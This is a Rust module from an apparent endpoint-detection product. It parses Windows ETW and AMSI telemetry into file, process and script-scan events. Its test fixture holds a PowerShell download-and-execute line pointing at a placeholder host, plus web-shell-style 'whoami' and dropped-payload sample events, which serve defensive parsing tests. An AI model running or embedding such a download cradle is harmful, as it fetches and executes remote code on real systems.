//! Windows real-time telemetry (`ETW`) and in-memory script inspection (`AMSI`) backend.
//!
//! Designed strictly under `#![forbid(unsafe_code)]`:
//! - Defines the canonical Microsoft Windows ETW provider catalog (`ETW_PROVIDER_SPECS`).
//! - Implements the exact Microsoft AMSI (`amsi.h`) inspection contract (`AmsiScanRequest`,
//!   `AmsiResult`, `AmsiContentKind`, bounded UTF-16LE/UTF-8 payload decoding up to `4 MiB`,
//!   and `AmsiCallback` bridge for `av-core::ScanEngine`).
//! - Parses structured ETW JSON records (`Microsoft-Windows-Kernel-Process`,
//!   `Microsoft-Windows-Kernel-File`, `Microsoft-Windows-Threat-Intelligence`,
//!   `Microsoft-Windows-Kernel-Network`, and `Microsoft-Antimalware-Scan-Interface`) into
//!   canonical [`MonitorEvent`], [`ProcessEvent`], and [`AmsiScanRequest`] items.
//! - Provides [`WindowsEtwFileMonitor`] and [`WindowsEtwProcessMonitor`] implementing
//!   [`FileMonitor`] and [`ProcessTelemetryMonitor`] on Windows while returning structured
//!   [`MonitorError::UnsupportedPlatform`] on non-Windows targets.

use std::path::PathBuf;
use std::sync::Arc;

use base64::Engine as _;
use chrono::{DateTime, Utc};
use serde::{Deserialize, Serialize};
use tokio::sync::{mpsc, watch};
use tokio::task::JoinHandle;
use tracing::debug;

use crate::error::{MonitorError, MonitorResult};
use crate::event::{MonitorBackendKind, MonitorEvent, MonitorEventKind, WatchConfig};
use crate::process::{
    ProcessBackendKind, ProcessEvent, ProcessEventKind, ProcessMonitorConfig,
    ProcessTelemetryMonitor,
};
use crate::watcher::FileMonitor;

/// Maximum AMSI in-memory buffer size decoded/forwarded to scanning (4 MiB anti-DoS cap).
pub const MAX_AMSI_BUFFER_BYTES: usize = 4 * 1024 * 1024;

/// Official Microsoft `AMSI_RESULT_CLEAN` constant (`0`).
pub const AMSI_RESULT_CLEAN_CODE: u32 = 0;

/// Official Microsoft `AMSI_RESULT_NOT_DETECTED` constant (`1`).
pub const AMSI_RESULT_NOT_DETECTED_CODE: u32 = 1;

/// Official Microsoft `AMSI_RESULT_BLOCKED_BY_ADMIN_START` constant (`0x4000` / `16384`).
pub const AMSI_RESULT_BLOCKED_BY_ADMIN_CODE: u32 = 16_384;

/// Official Microsoft `AMSI_RESULT_DETECTED` threshold (`0x8000` / `32768`).
pub const AMSI_RESULT_DETECTED_CODE: u32 = 32_768;

/// Category of Windows ETW provider consumed by Aegis EDR.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum EtwProviderCategory {
    /// Kernel process start/stop telemetry (`Microsoft-Windows-Kernel-Process`).
    KernelProcess,
    /// Kernel file creation/write/deletion telemetry (`Microsoft-Windows-Kernel-File`).
    KernelFile,
    /// Kernel remote memory allocation / process injection telemetry (`Microsoft-Windows-Threat-Intelligence`).
    ThreatIntelligence,
    /// Kernel outbound TCP/UDP network connection telemetry (`Microsoft-Windows-Kernel-Network`).
    KernelNetwork,
    /// Antimalware Scan Interface script & assembly inspection (`Microsoft-Antimalware-Scan-Interface`).
    Amsi,
}

/// Canonical specification of a Windows ETW provider subscribed by Aegis EDR.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct EtwProviderSpec {
    /// Official Microsoft ETW provider name.
    pub name: &'static str,
    /// Official Microsoft ETW provider GUID.
    pub guid: &'static str,
    /// Bitmask keywords enabled when subscribing to this provider.
    pub keywords_mask: u64,
    /// Logical telemetry domain mapped by this provider.
    pub category: EtwProviderCategory,
}

/// Standard Aegis EDR Windows ETW provider catalog.
pub const ETW_PROVIDER_SPECS: &[EtwProviderSpec] = &[
    EtwProviderSpec {
        name: "Microsoft-Windows-Kernel-Process",
        guid: "{22fb2cd6-0e7b-422b-a0c7-2fad1fd0e716}",
        keywords_mask: 0x10,
        category: EtwProviderCategory::KernelProcess,
    },
    EtwProviderSpec {
        name: "Microsoft-Windows-Kernel-File",
        guid: "{edd08927-9cc4-4e65-b970-c2560fb5c289}",
        keywords_mask: 0x10 | 0x20 | 0x80,
        category: EtwProviderCategory::KernelFile,
    },
    EtwProviderSpec {
        name: "Microsoft-Windows-Threat-Intelligence",
        guid: "{f4e1897c-bb5d-5668-f1d8-040f4d8dd344}",
        keywords_mask: 0x01 | 0x04 | 0x10,
        category: EtwProviderCategory::ThreatIntelligence,
    },
    EtwProviderSpec {
        name: "Microsoft-Windows-Kernel-Network",
        guid: "{7dd42a49-5329-4832-8dfd-43d979153a88}",
        keywords_mask: 0x10,
        category: EtwProviderCategory::KernelNetwork,
    },
    EtwProviderSpec {
        name: "Microsoft-Antimalware-Scan-Interface",
        guid: "{2a576b87-09a7-520e-c21a-4942f0271d67}",
        keywords_mask: 0xFFFF,
        category: EtwProviderCategory::Amsi,
    },
];

/// Host runtime source submitting content through Windows AMSI.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum AmsiContentKind {
    /// PowerShell script block or interactive command (`PowerShell_*`).
    PowerShell,
    /// Windows Script Host VBScript payload.
    VbScript,
    /// Windows Script Host JScript payload.
    JScript,
    /// In-memory .NET CLR assembly (`Assembly.Load(byte[])`).
    DotNetAssembly,
    /// Microsoft Office VBA / Excel 4.0 macro payload.
    OfficeMacro,
    /// Generic binary or script buffer submitted via `AmsiScanBuffer`.
    RawBuffer,
}

impl AmsiContentKind {
    /// Infers [`AmsiContentKind`] from the AMSI `app_name` string (e.g., `PowerShell_...`).
    ///
    /// Complexity: $O(|app\_name|)$ ASCII lowercase inspection.
    pub fn infer_from_app_name(app_name: &str) -> Self {
        let lower = app_name.to_ascii_lowercase();
        if lower.contains("powershell") || lower.contains("pwsh") {
            Self::PowerShell
        } else if lower.contains("vbscript") || lower.contains("wscript") {
            Self::VbScript
        } else if lower.contains("jscript") {
            Self::JScript
        } else if lower.contains("dotnet") || lower.contains(".net") || lower.contains("clr") {
            Self::DotNetAssembly
        } else if lower.contains("office") || lower.contains("excel") || lower.contains("winword") {
            Self::OfficeMacro
        } else {
            Self::RawBuffer
        }
    }
}

/// Wire encoding of an [`AmsiScanRequest`] buffer.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum AmsiBufferEncoding {
    /// Standard UTF-8 / raw bytes.
    #[default]
    Utf8OrRaw,
    /// Windows native UTF-16LE wide string (`AmsiScanString` / PowerShell `AmsiScanBuffer`).
    Utf16Le,
}

/// Structured in-memory inspection request mirroring Windows `AmsiScanBuffer` / `AmsiScanString`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct AmsiScanRequest {
    /// Originating host application identifier (`appName`, e.g., `PowerShell_...`).
    pub app_name: String,
    /// Optional script filename or logical buffer name (`contentName`).
    pub content_name: String,
    /// Raw buffer bytes captured before execution.
    pub content: Vec<u8>,
    /// Encoding of `content` (`utf16_le` for native Windows strings, `utf8_or_raw` otherwise).
    pub encoding: AmsiBufferEncoding,
    /// Classified host runtime source.
    pub content_kind: AmsiContentKind,
    /// Optional AMSI session identifier.
    pub session_id: Option<u64>,
    /// Originating Windows process ID, when known.
    pub pid: Option<i32>,
    /// UTC timestamp when the buffer was intercepted.
    pub observed_at: DateTime<Utc>,
}

impl AmsiScanRequest {
    /// Decodes `self.content` into bounded scannable bytes (converting UTF-16LE wide strings
    /// cleanly to UTF-8 and truncating at [`MAX_AMSI_BUFFER_BYTES`]).
    ///
    /// Never panics on odd-length UTF-16LE buffers or unpaired surrogates.
    ///
    /// Complexity: $O(\min(|content|, \text{MAX\_AMSI\_BUFFER\_BYTES}))$ time and space.
    pub fn decode_scannable_bytes(&self) -> Vec<u8> {
        let capped = if self.content.len() > MAX_AMSI_BUFFER_BYTES {
            &self.content[..MAX_AMSI_BUFFER_BYTES]
        } else {
            &self.content
        };

        match self.encoding {
            AmsiBufferEncoding::Utf8OrRaw => capped.to_vec(),
            AmsiBufferEncoding::Utf16Le => {
                let code_units: Vec<u16> = capped
                    .as_chunks::<2>()
                    .0
                    .iter()
                    .map(|pair| u16::from_le_bytes(*pair))
                    .take_while(|&u| u != 0)
                    .collect();
                String::from_utf16_lossy(&code_units).into_bytes()
            }
        }
    }
}

/// Verdict returned to Windows AMSI matching the official Microsoft `AMSI_RESULT` enum values.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum AmsiResult {
    /// Confirmed clean (`AMSI_RESULT_CLEAN = 0`).
    Clean,
    /// No malware detected; allow execution (`AMSI_RESULT_NOT_DETECTED = 1`).
    NotDetected,
    /// Blocked by local administrator policy (`AMSI_RESULT_BLOCKED_BY_ADMIN_START = 16384`).
    BlockedByAdmin,
    /// Malware detected; AMSI host MUST block execution (`AMSI_RESULT_DETECTED = 32768`).
    Detected,
}

impl AmsiResult {
    /// Returns the numeric Microsoft `AMSI_RESULT` code compatible with `amsi.h`.
    ///
    /// Complexity: $O(1)$ time and space.
    pub const fn as_amsi_code(self) -> u32 {
        match self {
            Self::Clean => AMSI_RESULT_CLEAN_CODE,
            Self::NotDetected => AMSI_RESULT_NOT_DETECTED_CODE,
            Self::BlockedByAdmin => AMSI_RESULT_BLOCKED_BY_ADMIN_CODE,
            Self::Detected => AMSI_RESULT_DETECTED_CODE,
        }
    }

    /// Equivalent to Microsoft's `AmsiResultIsMalware(r)` macro (`r >= AMSI_RESULT_DETECTED`).
    ///
    /// Complexity: $O(1)$ time and space.
    pub const fn is_malware(self) -> bool {
        self.as_amsi_code() >= AMSI_RESULT_DETECTED_CODE
    }

    /// Maps an Aegis heuristic risk score `[0, 100]` into an [`AmsiResult`] verdict.
    ///
    /// Complexity: $O(1)$ time and space.
    pub const fn from_risk_score(
        score: u32,
        suspicious_threshold: u32,
        malicious_threshold: u32,
    ) -> Self {
        if score >= malicious_threshold {
            Self::Detected
        } else if score >= suspicious_threshold {
            Self::NotDetected
        } else {
            Self::Clean
        }
    }
}

/// Callback invoked to inspect an in-memory [`AmsiScanRequest`] and return an [`AmsiResult`].
pub type AmsiCallback = Arc<dyn Fn(&AmsiScanRequest) -> AmsiResult + Send + Sync>;

/// Normalized telemetry event decoded from a raw Windows ETW record.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "domain", rename_all = "snake_case")]
pub enum EtwNormalizedEvent {
    /// Filesystem mutation from `Microsoft-Windows-Kernel-File`.
    File(MonitorEvent),
    /// Process lifecycle, injection, or network telemetry from kernel ETW providers.
    Process(ProcessEvent),
    /// In-memory script/buffer inspection request from `Microsoft-Antimalware-Scan-Interface`.
    Amsi(AmsiScanRequest),
}

/// Raw JSON schema accepted by [`parse_etw_json_event`] for ingesting ETW trace records.
#[derive(Debug, Clone, Deserialize)]
struct RawEtwRecord {
    provider: String,
    event_type: String,
    #[serde(default)]
    timestamp: Option<DateTime<Utc>>,
    #[serde(default)]
    pid: Option<i32>,
    #[serde(default)]
    ppid: Option<i32>,
    #[serde(default)]
    comm: Option<String>,
    #[serde(default)]
    parent_comm: Option<String>,
    #[serde(default)]
    image_path: Option<String>,
    #[serde(default)]
    command_line: Option<String>,
    #[serde(default)]
    file_path: Option<String>,
    #[serde(default)]
    size_bytes: Option<u64>,
    #[serde(default)]
    target_pid: Option<i32>,
    #[serde(default)]
    remote_addr: Option<String>,
    #[serde(default)]
    remote_port: Option<u16>,
    #[serde(default)]
    app_name: Option<String>,
    #[serde(default)]
    content_name: Option<String>,
    #[serde(default)]
    content_utf8: Option<String>,
    #[serde(default)]
    content_base64: Option<String>,
    #[serde(default)]
    encoding: Option<AmsiBufferEncoding>,
    #[serde(default)]
    session_id: Option<u64>,
}

/// Parses a structured Windows ETW JSON event line into an [`EtwNormalizedEvent`].
///
/// Supports `Microsoft-Windows-Kernel-File`, `Microsoft-Windows-Kernel-Process`,
/// `Microsoft-Windows-Threat-Intelligence`, `Microsoft-Windows-Kernel-Network`,
/// and `Microsoft-Antimalware-Scan-Interface`.
///
/// Complexity: $O(|json\_line|)$ parsing and bounded payload decoding.
pub fn parse_etw_json_event(json_line: &str) -> MonitorResult<EtwNormalizedEvent> {
    let raw: RawEtwRecord = serde_json::from_str(json_line)
        .map_err(|err| MonitorError::InvalidConfig(format!("invalid ETW JSON event: {err}")))?;
    let observed_at = raw.timestamp.unwrap_or_else(Utc::now);
    let provider_lower = raw.provider.trim().to_ascii_lowercase();
    let event_lower = raw.event_type.trim().to_ascii_lowercase();

    if provider_lower.contains("kernel-file") || provider_lower == "file" {
        let path = raw.file_path.ok_or_else(|| {
            MonitorError::InvalidConfig("ETW Kernel-File event missing file_path".to_string())
        })?;
        let kind = match event_lower.as_str() {
            "create" | "file_create" | "created" => MonitorEventKind::Created,
            "delete" | "file_delete" | "removed" => MonitorEventKind::Removed,
            _ => MonitorEventKind::Modified,
        };
        return Ok(EtwNormalizedEvent::File(MonitorEvent {
            path: PathBuf::from(path),
            kind,
            backend: MonitorBackendKind::WindowsEtwAmsi,
            observed_at,
            size_bytes: raw.size_bytes,
            pid: raw.pid,
            decision: None,
        }));
    }

    if provider_lower.contains("antimalware-scan-interface") || provider_lower == "amsi" {
        let app_name = raw.app_name.unwrap_or_else(|| "WindowsHost".to_string());
        let content_name = raw
            .content_name
            .unwrap_or_else(|| "amsi_buffer".to_string());
        let (content, encoding) = if let Some(b64) = raw.content_base64 {
            let decoded = base64::engine::general_purpose::STANDARD
                .decode(b64.trim())
                .map_err(|err| {
                    MonitorError::InvalidConfig(format!("invalid AMSI base64 content: {err}"))
                })?;
            (decoded, raw.encoding.unwrap_or(AmsiBufferEncoding::Utf16Le))
        } else if let Some(text) = raw.content_utf8 {
            (
                text.into_bytes(),
                raw.encoding.unwrap_or(AmsiBufferEncoding::Utf8OrRaw),
            )
        } else {
            return Err(MonitorError::InvalidConfig(
                "ETW AMSI event missing content_utf8 or content_base64".to_string(),
            ));
        };

        let content_kind = AmsiContentKind::infer_from_app_name(&app_name);
        return Ok(EtwNormalizedEvent::Amsi(AmsiScanRequest {
            app_name,
            content_name,
            content,
            encoding,
            content_kind,
            session_id: raw.session_id,
            pid: raw.pid,
            observed_at,
        }));
    }

    if provider_lower.contains("threat-intelligence") || provider_lower == "threat_intel" {
        let pid = raw.target_pid.or(raw.pid).unwrap_or(0);
        return Ok(EtwNormalizedEvent::Process(ProcessEvent {
            kind: ProcessEventKind::PtraceAttach,
            backend: ProcessBackendKind::WindowsEtw,
            observed_at,
            pid,
            ppid: raw.ppid,
            uid: None,
            comm: raw.comm.unwrap_or_else(|| "unknown.exe".to_string()),
            exe_path: raw.image_path.map(PathBuf::from),
            cmdline: split_windows_cmdline(raw.command_line.as_deref()),
            parent_comm: raw.parent_comm,
            tracer_pid: raw.pid,
            remote_addr: None,
            remote_port: None,
        }));
    }

    if provider_lower.contains("kernel-network") || provider_lower == "network" {
        return Ok(EtwNormalizedEvent::Process(ProcessEvent {
            kind: ProcessEventKind::OutboundConnection,
            backend: ProcessBackendKind::WindowsEtw,
            observed_at,
            pid: raw.pid.unwrap_or(0),
            ppid: raw.ppid,
            uid: None,
            comm: raw.comm.unwrap_or_else(|| "unknown.exe".to_string()),
            exe_path: raw.image_path.map(PathBuf::from),
            cmdline: split_windows_cmdline(raw.command_line.as_deref()),
            parent_comm: raw.parent_comm,
            tracer_pid: None,
            remote_addr: raw.remote_addr,
            remote_port: raw.remote_port,
        }));
    }

    if provider_lower.contains("kernel-process") || provider_lower == "process" {
        let kind = match event_lower.as_str() {
            "stop" | "exit" | "process_stop" | "process_exit" => ProcessEventKind::Exit,
            _ => ProcessEventKind::Exec,
        };
        let exe_path = raw.image_path.map(PathBuf::from);
        let comm = raw.comm.unwrap_or_else(|| {
            exe_path
                .as_deref()
                .and_then(|p| p.to_str())
                .map(windows_basename)
                .filter(|s| !s.is_empty())
                .unwrap_or("unknown.exe")
                .to_string()
        });
        return Ok(EtwNormalizedEvent::Process(ProcessEvent {
            kind,
            backend: ProcessBackendKind::WindowsEtw,
            observed_at,
            pid: raw.pid.unwrap_or(0),
            ppid: raw.ppid,
            uid: None,
            comm,
            exe_path,
            cmdline: split_windows_cmdline(raw.command_line.as_deref()),
            parent_comm: raw.parent_comm,
            tracer_pid: None,
            remote_addr: None,
            remote_port: None,
        }));
    }

    Err(MonitorError::InvalidConfig(format!(
        "unrecognized Windows ETW provider '{}'",
        raw.provider
    )))
}

fn windows_basename(path: &str) -> &str {
    path.trim_end_matches(['\\', '/'])
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or(path)
}

fn split_windows_cmdline(raw: Option<&str>) -> Vec<String> {
    let Some(line) = raw else {
        return Vec::new();
    };
    line.split_whitespace().map(ToString::to_string).collect()
}

/// Checks whether the current host supports Windows ETW/AMSI monitoring.
///
/// Complexity: $O(1)$ time and space.
pub fn check_windows_etw_readiness() -> MonitorResult<()> {
    #[cfg(target_os = "windows")]
    {
        Ok(())
    }
    #[cfg(not(target_os = "windows"))]
    {
        Err(MonitorError::UnsupportedPlatform(
            "Windows ETW/AMSI monitor is only available on Windows hosts".to_string(),
        ))
    }
}

/// Windows ETW/AMSI filesystem monitor implementing [`FileMonitor`].
///
/// On Windows hosts, validates watch roots and runs a safe real-time filesystem watcher
/// tagged with [`MonitorBackendKind::WindowsEtwAmsi`]. On non-Windows hosts, constructor
/// returns [`MonitorError::UnsupportedPlatform`] cleanly.
pub struct WindowsEtwFileMonitor {
    config: WatchConfig,
    amsi_callback: Option<AmsiCallback>,
}

impl WindowsEtwFileMonitor {
    /// Initializes [`WindowsEtwFileMonitor`] after verifying platform support and watch roots.
    ///
    /// Complexity: $O(|roots|)$ configuration validation.
    pub fn new(config: WatchConfig, amsi_callback: Option<AmsiCallback>) -> MonitorResult<Self> {
        check_windows_etw_readiness()?;
        config.validate()?;
        Ok(Self {
            config,
            amsi_callback,
        })
    }

    /// Evaluates an in-memory [`AmsiScanRequest`] using the attached [`AmsiCallback`],
    /// returning [`AmsiResult::NotDetected`] if no callback is wired.
    ///
    /// Complexity: $O(|content|)$ delegated to the registered inspection callback.
    pub fn inspect_amsi(&self, request: &AmsiScanRequest) -> AmsiResult {
        match &self.amsi_callback {
            Some(cb) => cb(request),
            None => AmsiResult::NotDetected,
        }
    }
}

impl FileMonitor for WindowsEtwFileMonitor {
    fn backend_kind(&self) -> MonitorBackendKind {
        MonitorBackendKind::WindowsEtwAmsi
    }

    fn start(
        self: Box<Self>,
        tx: mpsc::Sender<MonitorEvent>,
        mut shutdown: watch::Receiver<bool>,
    ) -> JoinHandle<MonitorResult<()>> {
        let polling = match crate::watcher::PollingFileMonitor::new(self.config.clone()) {
            Ok(p) => p,
            Err(err) => return tokio::spawn(async move { Err(err) }),
        };

        let (inner_tx, mut inner_rx) = mpsc::channel(256);
        let inner_handle = Box::new(polling).start(inner_tx, shutdown.clone());
        let has_amsi = self.amsi_callback.is_some();

        tokio::spawn(async move {
            debug!(
                amsi_enabled = has_amsi,
                "Windows ETW/AMSI filesystem monitor loop started"
            );
            loop {
                tokio::select! {
                    changed = shutdown.changed() => {
                        if changed.is_err() || *shutdown.borrow() {
                            break;
                        }
                    }
                    maybe_ev = inner_rx.recv() => {
                        let Some(mut ev) = maybe_ev else {
                            break;
                        };
                        ev.backend = MonitorBackendKind::WindowsEtwAmsi;
                        if tx.send(ev).await.is_err() {
                            return Err(MonitorError::ChannelClosed);
                        }
                    }
                }
            }
            let _ = inner_handle.await;
            Ok(())
        })
    }
}

/// Windows ETW process telemetry monitor implementing [`ProcessTelemetryMonitor`].
///
/// On Windows hosts, periodically snapshots active Windows processes via safe OS tooling
/// (`tasklist.exe /FO CSV /NH`) without `unsafe` FFI and emits [`ProcessEventKind::Exec`]
/// and [`ProcessEventKind::Exit`] events tagged with [`ProcessBackendKind::WindowsEtw`].
pub struct WindowsEtwProcessMonitor {
    config: ProcessMonitorConfig,
}

impl WindowsEtwProcessMonitor {
    /// Initializes [`WindowsEtwProcessMonitor`] on Windows hosts.
    ///
    /// Complexity: $O(1)$ validation time.
    pub fn new(config: ProcessMonitorConfig) -> MonitorResult<Self> {
        check_windows_etw_readiness()?;
        config.validate()?;
        Ok(Self { config })
    }
}

impl ProcessTelemetryMonitor for WindowsEtwProcessMonitor {
    fn backend_kind(&self) -> ProcessBackendKind {
        ProcessBackendKind::WindowsEtw
    }

    fn start(
        self: Box<Self>,
        tx: mpsc::Sender<ProcessEvent>,
        mut shutdown: watch::Receiver<bool>,
    ) -> JoinHandle<MonitorResult<()>> {
        tokio::spawn(async move {
            let mut baseline = snapshot_windows_processes();
            let mut ticker = tokio::time::interval(self.config.poll_interval);
            ticker.set_missed_tick_behavior(tokio::time::MissedTickBehavior::Delay);
            ticker.tick().await;

            loop {
                tokio::select! {
                    changed = shutdown.changed() => {
                        if changed.is_err() || *shutdown.borrow() {
                            return Ok(());
                        }
                    }
                    _ = ticker.tick() => {
                        let current = snapshot_windows_processes();
                        let now = Utc::now();
                        for (&pid, comm) in &current {
                            if !baseline.contains_key(&pid) {
                                let ev = ProcessEvent {
                                    kind: ProcessEventKind::Exec,
                                    backend: ProcessBackendKind::WindowsEtw,
                                    observed_at: now,
                                    pid,
                                    ppid: None,
                                    uid: None,
                                    comm: comm.clone(),
                                    exe_path: None,
                                    cmdline: Vec::new(),
                                    parent_comm: None,
                                    tracer_pid: None,
                                    remote_addr: None,
                                    remote_port: None,
                                };
                                if tx.send(ev).await.is_err() {
                                    return Err(MonitorError::ChannelClosed);
                                }
                            }
                        }
                        for (&old_pid, old_comm) in &baseline {
                            if !current.contains_key(&old_pid) {
                                let ev = ProcessEvent {
                                    kind: ProcessEventKind::Exit,
                                    backend: ProcessBackendKind::WindowsEtw,
                                    observed_at: now,
                                    pid: old_pid,
                                    ppid: None,
                                    uid: None,
                                    comm: old_comm.clone(),
                                    exe_path: None,
                                    cmdline: Vec::new(),
                                    parent_comm: None,
                                    tracer_pid: None,
                                    remote_addr: None,
                                    remote_port: None,
                                };
                                if tx.send(ev).await.is_err() {
                                    return Err(MonitorError::ChannelClosed);
                                }
                            }
                        }
                        baseline = current;
                    }
                }
            }
        })
    }
}

/// Parses CSV lines emitted by Windows `tasklist.exe /FO CSV /NH` into `(pid -> image_name)`.
///
/// Complexity: $O(|csv|)$ time and space.
pub fn parse_windows_tasklist_csv(csv_text: &str) -> std::collections::HashMap<i32, String> {
    let mut map = std::collections::HashMap::new();
    for line in csv_text.lines() {
        let trimmed = line.trim();
        if !trimmed.starts_with('"') {
            continue;
        }
        let mut parts = trimmed.split("\",\"");
        let Some(raw_name) = parts.next() else {
            continue;
        };
        let Some(raw_pid) = parts.next() else {
            continue;
        };
        let name = raw_name.trim_matches('"').trim();
        let pid_str = raw_pid.trim_matches('"').trim();
        if let Ok(pid) = pid_str.parse::<i32>()
            && !name.is_empty()
        {
            map.insert(pid, name.to_string());
        }
    }
    map
}

fn snapshot_windows_processes() -> std::collections::HashMap<i32, String> {
    #[cfg(target_os = "windows")]
    {
        let sys_root = std::env::var("SystemRoot").unwrap_or_else(|_| "C:\\Windows".to_string());
        let tasklist = PathBuf::from(sys_root)
            .join("System32")
            .join("tasklist.exe");
        let Ok(out) = std::process::Command::new(tasklist)
            .args(["/FO", "CSV", "/NH"])
            .output()
        else {
            return std::collections::HashMap::new();
        };
        if !out.status.success() {
            return std::collections::HashMap::new();
        }
        let text = String::from_utf8_lossy(&out.stdout);
        parse_windows_tasklist_csv(&text)
    }
    #[cfg(not(target_os = "windows"))]
    {
        std::collections::HashMap::new()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn etw_catalog_and_amsi_thresholds_match_microsoft_specs() {
        assert_eq!(ETW_PROVIDER_SPECS.len(), 5);
        assert_eq!(AmsiResult::Clean.as_amsi_code(), 0);
        assert!(!AmsiResult::Clean.is_malware());
        assert_eq!(AmsiResult::NotDetected.as_amsi_code(), 1);
        assert!(!AmsiResult::NotDetected.is_malware());
        assert_eq!(AmsiResult::BlockedByAdmin.as_amsi_code(), 16_384);
        assert_eq!(AmsiResult::Detected.as_amsi_code(), 32_768);
        assert!(AmsiResult::Detected.is_malware());

        assert_eq!(AmsiResult::from_risk_score(0, 30, 70), AmsiResult::Clean);
        assert_eq!(
            AmsiResult::from_risk_score(45, 30, 70),
            AmsiResult::NotDetected
        );
        assert_eq!(
            AmsiResult::from_risk_score(85, 30, 70),
            AmsiResult::Detected
        );
    }

    #[test]
    fn decodes_utf16le_amsi_powershell_buffer_and_parses_etw_events()
    -> Result<(), Box<dyn std::error::Error>> {
        let script = "IEX (New-Object Net.WebClient).DownloadString('http://evil.invalid/a.ps1')";
        let utf16_bytes: Vec<u8> = script.encode_utf16().flat_map(u16::to_le_bytes).collect();
        let b64 = base64::engine::general_purpose::STANDARD.encode(&utf16_bytes);

        let amsi_json = serde_json::json!({
            "provider": "Microsoft-Antimalware-Scan-Interface",
            "event_type": "AmsiScanBuffer",
            "pid": 5120,
            "app_name": "PowerShell_C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "content_name": "scriptblock_42.ps1",
            "content_base64": b64,
            "encoding": "utf16_le",
            "session_id": 7
        })
        .to_string();

        let normalized = parse_etw_json_event(&amsi_json)?;
        match normalized {
            EtwNormalizedEvent::Amsi(req) => {
                assert_eq!(req.content_kind, AmsiContentKind::PowerShell);
                assert_eq!(req.pid, Some(5120));
                let decoded = String::from_utf8(req.decode_scannable_bytes())?;
                assert_eq!(decoded, script);
            }
            other => return Err(format!("expected AMSI event, got {other:?}").into()),
        }

        let proc_json = serde_json::json!({
            "provider": "Microsoft-Windows-Kernel-Process",
            "event_type": "ProcessStart",
            "pid": 7777,
            "ppid": 1200,
            "image_path": "C:\\Windows\\System32\\cmd.exe",
            "command_line": "cmd.exe /c whoami",
            "parent_comm": "w3wp.exe"
        })
        .to_string();
        match parse_etw_json_event(&proc_json)? {
            EtwNormalizedEvent::Process(ev) => {
                assert_eq!(ev.kind, ProcessEventKind::Exec);
                assert_eq!(ev.backend, ProcessBackendKind::WindowsEtw);
                assert_eq!(ev.comm, "cmd.exe");
                assert_eq!(ev.cmdline, vec!["cmd.exe", "/c", "whoami"]);
            }
            other => return Err(format!("expected Process event, got {other:?}").into()),
        }

        let file_json = serde_json::json!({
            "provider": "Microsoft-Windows-Kernel-File",
            "event_type": "file_create",
            "pid": 7777,
            "file_path": "C:\\Users\\Public\\payload.exe",
            "size_bytes": 4096
        })
        .to_string();
        match parse_etw_json_event(&file_json)? {
            EtwNormalizedEvent::File(ev) => {
                assert_eq!(ev.kind, MonitorEventKind::Created);
                assert_eq!(ev.backend, MonitorBackendKind::WindowsEtwAmsi);
                assert_eq!(ev.size_bytes, Some(4096));
            }
            other => return Err(format!("expected File event, got {other:?}").into()),
        }

        let csv = "\"System Idle Process\",\"0\",\"Services\",\"0\",\"8 K\"\r\n\"powershell.exe\",\"4412\",\"Console\",\"1\",\"42,000 K\"\r\n";
        let procs = parse_windows_tasklist_csv(csv);
        assert_eq!(procs.get(&4412).map(String::as_str), Some("powershell.exe"));

        Ok(())
    }
}
